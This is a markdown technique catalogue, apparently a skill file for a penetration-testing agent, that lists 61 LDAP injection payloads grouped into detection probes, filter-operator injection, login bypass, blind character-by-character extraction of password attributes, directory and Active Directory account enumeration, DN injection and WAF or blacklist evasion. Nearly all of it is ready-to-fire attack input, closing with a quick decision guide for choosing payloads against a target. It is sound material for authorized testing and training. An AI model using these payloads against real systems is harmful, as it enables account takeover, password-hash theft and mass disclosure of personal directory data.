# LDAP Injection Technique Catalog (55+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete payload
and when to use it. Grouped §A–§H. Foundation is the
[OWASP WSTG](https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/06-Testing_for_LDAP_Injection/)
and [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection);
advanced entries draw on [RFC 4515](https://www.rfc-editor.org/rfc/rfc4515)/[RFC 4514](https://www.rfc-editor.org/rfc/rfc4514),
Chema Alonso & José Parada's *LDAP Injection & Blind LDAP Injection* (Black Hat Europe
2008), [ldap.com](https://ldap.com/2018/05/04/understanding-and-defending-against-ldap-injection-attacks/),
and AD extensible-match docs. LDAP is a smaller class than SQLi/XSS, so this is
enumerated exhaustively across operator permutations, blind-extraction steps, attribute
enumeration, auth-bypass variants, and AD/OpenLDAP specifics — **no padding**.

> **Count check:** §A 8 · §B 10 · §C 8 · §D 9 · §E 6 · §F 5 · §G 7 · §H 8 =
> **61** distinct techniques. Pick by context (`02`) and directory (`01` §6).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. Balance
parentheses against the app's real template before firing.

---

## §A — Detection & confirmation primitives

**▸ A1. Wildcard presence probe ★.** The single highest-signal test. A substring `*` that
returns *more* entries than a literal value proves the `*` reaches the filter unescaped.
```
*                 → (cn=*)   matches every entry with that attribute
```

**▸ A2. Open-paren fault probe.** An unescaped `(` unbalances the filter → parse error /
500 / empty result that a benign value doesn't cause.
```
(                 → (cn=()   malformed → LDAP error
```

**▸ A3. Close-paren fault probe.** `)` closes the clause early; the trailing app-appended
text becomes stray syntax.
```
)                 → (cn=))   malformed
```

**▸ A4. Backslash probe.** `\` starts an escape sequence; a lone `\` (or `\)` ) often errors
or is mishandled — confirms the value isn't being safely escaped.
```
\                 \)        \28
```

**▸ A5. NUL-byte truncation probe.** `%00` can terminate the filter string in some
native/C back-ends, dropping everything the app appends after your input.
```
*)(uid=*))%00     → everything after NUL ignored by the underlying lib
```

**▸ A6. Boolean-parity probe ★.** Build a logically-TRUE vs logically-FALSE pair that the
app distinguishes (rows vs none, login ok vs fail).
```
*)(uid=*          (TRUE / match-all branch)
*)(uid=nonexistent‹rand›   (FALSE / no match)
```

**▸ A7. AND-no-op probe.** `)(&)` injects an empty AND, which many servers treat as
"absolute true", confirming operator injection.
```
admin)(&)         → (&(uid=admin)(&))...
```

**▸ A8. Error-vs-success oracle.** When no rows render, a *malformed* filter (error page)
vs a *valid* filter (normal page) is itself a usable one-bit channel — basis for
error-based blind (`05`).
```
‹valid-balanced-payload›   vs   ‹deliberately-unbalanced-payload›
```

---

## §B — Filter-operator & structure injection

**▸ B1. AND injection (`&`).** Prepend an AND to add a mandatory clause.
```
*)(&(objectClass=*)          narrows/combines conditions
```

**▸ B2. OR injection (`|`) ★.** Add an OR branch that is independently true → widens the
result set regardless of the original clause.
```
*)(|(uid=*                   → (cn=*)(|(uid=*     everything matches via the OR
```

**▸ B3. NOT injection (`!`).** Negate a clause — invert a deny-list or a "disabled" filter.
```
*)(!(cn=zzzz)                negate to force a match
admin)(!(&(1=0               open a NOT( AND( false )) wrapper (see C4)
```

**▸ B4. Always-true appended OR ★.** The canonical WSTG payload: close the clause, satisfy
the AND, then dangle an OR that swallows the app's tail.
```
*)(uid=*))(|(uid=*
  → (&(uid=*)(uid=*))(|(uid=*)(userPassword=‹pass›))
```

**▸ B5. Presence filter (`=*`).** Match entries where an attribute merely exists — widen,
or test which attributes are populated.
```
*)(mail=*                    entries that have a mail attribute
```

**▸ B6. Substring wildcard narrowing ★.** `a*`, `*a*`, `*a` — the primitive behind all
blind extraction and partial enumeration.
```
a*          *admin*          *@corp.com
```

**▸ B7. Approximate match (`~=`).** "Sounds-like" matching (OpenLDAP/389-DS) — fuzzy
enumeration and a filter-diversity bypass when `=` is filtered.
```
*)(sn~=admin
```

**▸ B8. Range comparison (`>=` / `<=`).** No `<`/`>` exist; use `>=`/`<=` for numeric/
ordinal attributes (uidNumber, badPwdCount) and for ordered extraction.
```
*)(uidNumber>=0               *)(uidNumber<=65535
```

**▸ B9. Parenthesis-balancing tail.** Append exactly the `)` needed so the whole filter
parses; count the app's trailing parens and match them.
```
*))                           close your clause + the outer AND
*)(uid=*)                     self-balanced OR-free match-all
```

**▸ B10. NUL / dangling-clause terminator.** End your payload so the app's appended text is
either NUL-truncated or absorbed into a harmless dangling clause.
```
*)(uid=*))%00                 truncate (native back-ends)
*)(uid=*))(|(uid=*            absorb the tail into a trailing (|(uid=‹tail›...))
```

---

## §C — Authentication / bind bypass

**▸ C1. Dual-wildcard login ★.** Both fields `*`. If the filter is
`(&(uid=*)(userPassword=*))` it matches the first entry with any password set → logged in.
```
user = *        pass = *
```

**▸ C2. Classic always-true username ★.** The textbook bypass; logs you in as the first
directory entry (often an admin/service account high in the tree).
```
user = *)(uid=*))(|(uid=*        pass = anything
```

**▸ C3. Empty-AND bypass.** `)(&)` → absolute-true; works where the app appends one `)`.
```
user = admin)(&)                 pass = anything
```

**▸ C4. NOT-wrapped false bypass.** Wrap the password clause in `NOT(AND(false …))` so it
can never fail. From PayloadsAllTheThings.
```
user = admin)(!(&(1=0           pass = q))
  → (&(uid=admin)(!(&(1=0)(userPassword=q))))
```

**▸ C5. Target a specific user without password ★.** Name the privileged account and
neutralise only the password check — you log in *as that user*.
```
user = admin)(&))%00             (NUL-truncate the userPassword clause)
user = admin)(|(uid=*            (OR away the password requirement)
```

**▸ C6. Password-field wildcard.** Leave the username literal and wildcard the password
clause — useful when only the password field is unescaped.
```
user = admin      pass = *)(uid=*
```

**▸ C7. Comment/truncate the password clause.** Inject so the `(userPassword=…)` portion
is dropped entirely (NUL, or an unbalanced structure the server tolerates).
```
user = admin)(cn=*))%00
```

**▸ C8. Anonymous/null-bind fallthrough.** Some stacks, on an "empty" or wildcard result,
fall back to an anonymous bind and treat it as success. Test empty password + `*` user and
watch for authenticated state without a real credential. ⚑ Verify it's truly auth bypass,
not just a blank error page.

---

## §D — Blind boolean & time-based extraction

Full workflow and automation in `05-blind-extraction.md`. These are the catalog entries.

**▸ D1. Boolean oracle baseline ★.** Establish the TRUE vs FALSE signatures (login
ok/fail, rows present/absent, response length).
```
‹user›*)(uid=*)        (TRUE)        ‹user›*)(uid=zz‹rand›)    (FALSE)
```

**▸ D2. Attribute-presence oracle ★.** Confirm a target attribute exists on an entry before
walking its value.
```
*)(userPassword=*                 does this entry have userPassword?
admin)(mail=*                     does admin have a mail attr?
```

**▸ D3. Char-by-char value extraction via wildcard narrowing ★★.** The core blind
technique. Fix each leading character by testing `(attr=‹known›‹guess›*)`; keep the char
that returns TRUE, advance.
```
(&(sn=admin)(password=A*)  : KO      (&(sn=admin)(password=M*)  : OK
(&(sn=admin)(password=MA*) : KO  ...  (&(sn=admin)(password=MY*) : OK   → "MY..."
```
As an injected request field: `search=admin*)(userPassword=M*`.

**▸ D4. Terminal / length confirmation.** Drop the trailing `*` — a match on the exact
string (no wildcard) means you've reached the end of the value.
```
(&(sn=admin)(password=MYKE))      no trailing * and still OK → value is "MYKE"
```

**▸ D5. Length discovery via wildcard counting.** Use `*` padding or `>=`/`<=` on a length
to bound the value before char-walking.
```
*)(cn=?????*                      (some apps) fixed-count probing
```

**▸ D6. Case-sensitivity-aware stepping.** `userPassword`/binary attrs can match
case-sensitively; iterate upper, lower, digits, then symbols `_@{}-/()!"$%=^[]:;`.
```
alphabet = a-z A-Z 0-9 _@{}-/()!"$%=^[]:;
```

**▸ D7. `userPassword` OctetString byte-matching ★.** `userPassword` is an OCTET STRING,
not a plain string — match raw bytes with the octetStringMatch OID `2.5.13.18`.
```
userPassword:2.5.13.18:=\xx                one byte
userPassword:2.5.13.18:=\xx\xx             two bytes ...
```

**▸ D8. No-wildcard positional extraction.** Where `*` is filtered, still narrow by
appending a candidate char with no trailing wildcard and reading the oracle (slower, but
`*`-free).
```
search=admin)(password=M)        → TRUE only if value == "M" (combine with length)
```

**▸ D9. Time-based oracle.** When even the boolean signal is hidden, force an expensive
filter conditionally (huge wildcard scan, AD `:1.2.840.113556.1.4.1941:` chain, deep
subtree) and measure latency. ⚑ Weak/noisy in LDAP — average several requests.
```
*)(memberOf:1.2.840.113556.1.4.1941:=cn=‹huge-group›,...   (AD recursive → slow)
```

---

## §E — Attribute & object enumeration (in-band)

**▸ E1. Attribute discovery via injected clause ★.** Inject `*)(‹ATTR›=*` for candidate
names; a TRUE/visible result means the attribute exists. PayloadsAllTheThings default list:
```
*)(userPassword=*   *)(cn=*   *)(sn=*   *)(mail=*   *)(givenName=*
*)(objectClass=*    *)(commonName=*   *)(surname=*   *)(name=*
```

**▸ E2. objectClass enumeration.** Fingerprint entry types and the schema (AD vs OpenLDAP
differ: `user`/`group`/`computer` vs `inetOrgPerson`/`posixAccount`).
```
*)(objectClass=*                    list all objectClasses present
*)(objectClass=inetOrgPerson        OpenLDAP person test
*)(objectClass=user                 AD person test
```

**▸ E3. Full directory dump ★.** The widest in-band impact — one wildcard enumerates every
person entry (names, emails, phone, title).
```
*)(objectClass=person)             or simply   *   in a (cn=…) context
```

**▸ E4. User/account enumeration by pattern.** Harvest usernames/emails with substring
wildcards — GDPR-grade disclosure and recon for password spraying.
```
*)(uid=a*     *)(mail=*@corp.com     *)(sAMAccountName=svc_*   (AD service accts)
```

**▸ E5. Requested-attribute injection.** Where the app lets you choose returned attributes,
add secret ones so they render.
```
fields=cn,mail,userPassword,memberOf
```

**▸ E6. Error-message schema leak.** Malformed filters often echo server type/version and
attribute/syntax names in the error — fingerprint the directory and valid attributes.
```
(                 → "...LDAP: error code 87 - Bad search filter..." etc.
```

---

## §F — DN (Distinguished Name) injection

Different context, different escaping (RFC 4514); `*` is literal here.

**▸ F1. RDN re-rooting.** Inject a comma to re-point which subtree/entry the bind or search
targets.
```
user = admin,ou=admins,dc=x        → uid=admin,ou=admins,dc=x,ou=people,dc=x
```

**▸ F2. Multi-valued RDN (`+`).** Append a second naming attribute to steer resolution.
```
user = x+uid=admin                 → uid=x+uid=admin,ou=people,dc=x
```

**▸ F3. Escaped-comma smuggling.** If the app naively decodes `\2c`/`\,`, smuggle a DN
separator past a weak filter.
```
user = admin\2cou=admins
```

**▸ F4. Base-DN / search-base injection.** When input builds the search base (not the
filter), redirect the search to another subtree (e.g. a privileged OU) or widen scope.
```
base = ou=admins,dc=x              (if base is attacker-influenced)
```

**▸ F5. DN ↔ filter escaper mismatch ★.** A field DN-escaped but used in a filter (or
vice-versa) leaves the *other* context's metacharacters live — exploit whichever the
escaper missed. (Root cause per [OWASP cheat sheet](https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html).)

---

## §G — Active Directory vs OpenLDAP specifics

**▸ G1. AD matching-rule-in-chain (nested groups) ★.** OID `1.2.840.113556.1.4.1941`
resolves nested `memberOf`/`member` recursively — abuse to satisfy a membership/authz
check through transitive membership, or to force a slow query (timing oracle).
```
*)(memberOf:1.2.840.113556.1.4.1941:=cn=Domain Admins,ou=groups,dc=x
```
(See [Cloudera: Nested LDAP Group Resolution](https://docs.cloudera.com/cdp-private-cloud-base/latest/security-how-to-guides/topics/cm-security-nested-ldapgroup-resolution.html).)

**▸ G2. AD bitwise AND (`803`).** Test a flag bit in an integer attribute (e.g.
`userAccountControl`) — enumerate disabled/locked/no-password accounts.
```
*)(userAccountControl:1.2.840.113556.1.4.803:=2       ACCOUNTDISABLE bit
*)(userAccountControl:1.2.840.113556.1.4.803:=32      PASSWD_NOTREQD / don't-require-preauth families
```

**▸ G3. AD bitwise OR (`804`).** Match entries where *any* of the given bits are set.
```
*)(userAccountControl:1.2.840.113556.1.4.804:=18
```

**▸ G4. AD identity-attribute filters.** AD authenticates/looks up on
`sAMAccountName`/`userPrincipalName`, not `uid` — target those.
```
*)(sAMAccountName=*        *)(userPrincipalName=*@corp.com
```

**▸ G5. AD unreadable secrets ⚑.** `unicodePwd`/password hashes are **never** returned by
search — don't waste requests char-walking them. Pivot to readable high-value attrs:
`userPassword` (if present), `description` (creds-in-description is common),
`ms-Mcs-AdmPwd` (LAPS, if ACL allows), `memberOf`, `servicePrincipalName`.
```
*)(description=*pass*        *)(servicePrincipalName=*     (SPN → Kerberoast recon)
```

**▸ G6. OpenLDAP readable `userPassword` ★.** OpenLDAP/389-DS may return a hashed
`userPassword` (`{SSHA}`, `{MD5}`, `{CRYPT}`) to a sufficiently-privileged/anon bind —
extract it in-band or blind, then crack offline.
```
*)(userPassword=*            then read/extract the {SSHA}… value
```

**▸ G7. Extensible match without attribute name.** `(:‹rule›:=val)` matches across all
attributes — broad search / filter-diversity bypass.
```
*)(:caseIgnoreMatch:=admin
```

---

## §H — Filter-manipulation / WAF & blacklist bypass

Full detail in `04-filter-manipulation.md`.

**▸ H1. Hex-escape the metachar you need ★.** If `*`/`(`/`)` are stripped but the app
*decodes* `\NN`, smuggle them as RFC 4515 escapes.
```
\2a (*)    \28 (()    \29 ())    \5c (\)
```

**▸ H2. Double / mixed URL-encoding.** Proxy/WAF decodes once, app decodes again.
```
%252a → %2a → *            %2528 → %28 → (
```

**▸ H3. NUL-byte filter truncation.** Drop the rest of the filter (and any WAF-inspected
tail) in native back-ends.
```
*)(uid=*))%00
```

**▸ H4. Operator substitution.** Blocked `|`? use `&`/`!` logic (De Morgan). Blocked `=`?
use `~=`, `>=`, `<=`, or an extensible match `:=`.
```
*)(!(!(uid=*))         ≈ OR via double-NOT      *)(sn~=admin   instead of =
```

**▸ H5. Whitespace / case in attribute names.** Attribute names are case-insensitive and
tolerate surrounding spaces in many parsers — dodge exact-string blacklists.
```
*)( UserPassword =*        *)(USERPASSWORD=*
```

**▸ H6. Presence instead of value.** If value matching is filtered, `attr=*` presence still
leaks existence and enumerates.
```
*)(userPassword=*
```

**▸ H7. HTTP parameter pollution / split.** Split a payload across duplicate params or
multipart parts the app concatenates but the WAF sees as fragments.
```
?q=*)(&q=uid=*))(|(uid=*
```

**▸ H8. Over-wide wildcard to dodge value-length checks.** Where long values are blocked,
a single `*` (match-all) achieves the dump without a long string.
```
*
```

---

## Choosing fast

- Login/bind? → §C (start `*)(uid=*))(|(uid=*`, then `admin)(&)`, then `admin)(!(&(1=0`).
- Search that renders rows? → §E (dump/enumerate) after confirming with §A1.
- Only yes/no or latency? → §D (boolean char-walk; timing as last resort).
- `*` is literal, `,`/`)` break? → §F (DN injection).
- Active Directory? → §G (identity attrs, matching-rule-in-chain, bitwise, no pwd read).
- A metachar is filtered? → §H and `04-filter-manipulation.md`.
